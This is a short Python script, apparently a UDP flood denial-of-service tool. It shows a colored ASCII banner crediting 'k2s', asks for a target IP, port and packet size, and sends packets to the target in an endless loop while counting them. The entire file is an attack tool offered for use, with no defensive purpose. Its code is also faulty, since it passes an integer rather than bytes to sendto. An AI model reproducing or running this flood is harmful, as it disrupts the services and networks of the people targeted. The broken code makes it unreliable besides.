import socket
import random
from pystyle import Center, Colorate, Colors, Anime
from colorama import Fore
import os

os.system('cls')
print(Colorate.Horizontal(Colors.yellow_to_red,"""
 /$$   /$$  /$$$$$$  /$$$$$$$$ /$$$$$$  /$$$$$$  /$$$$$$$$
| $$$ | $$ /$$__  $$| $$_____/|_  $$_/ /$$__  $$| $$_____/
| $$$$| $$| $$  \ $$| $$        | $$  | $$  \__/| $$
| $$ $$ $$| $$  | $$| $$$$$     | $$  | $$      | $$$$$
| $$  $$$$| $$  | $$| $$__/     | $$  | $$      | $$__/
| $$\  $$$| $$  | $$| $$        | $$  | $$    $$| $$
| $$ \  $$|  $$$$$$/| $$       /$$$$$$|  $$$$$$/| $$$$$$$$
|__/  \__/ \______/ |__/      |______/ \______/ |________/

                ┏━━━━━━━━━━━━━━━━━━━━━┓
                ┃  Author : k2s       ┃
                ┗━━━━━━━━━━━━━━━━━━━━━┛
                          
"""))
dest_ip = input("Target: ") 
dest_port = int(input("Port: "))  
packet_size = int(input("Packet size: "))  
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
packet_count = 0

try:
    while True:
        sock.sendto(packet_size, (dest_ip, dest_port))
        packet_count += 1
        print(Colorate.Horizontal(Colors.yellow_to_red,f"Packets sent: {packet_count}"))
except KeyboardInterrupt:
    print("\nAttack stopped by user.")
    sock.close()
except Exception as e:
    print(f"Error: {e}")
    sock.close()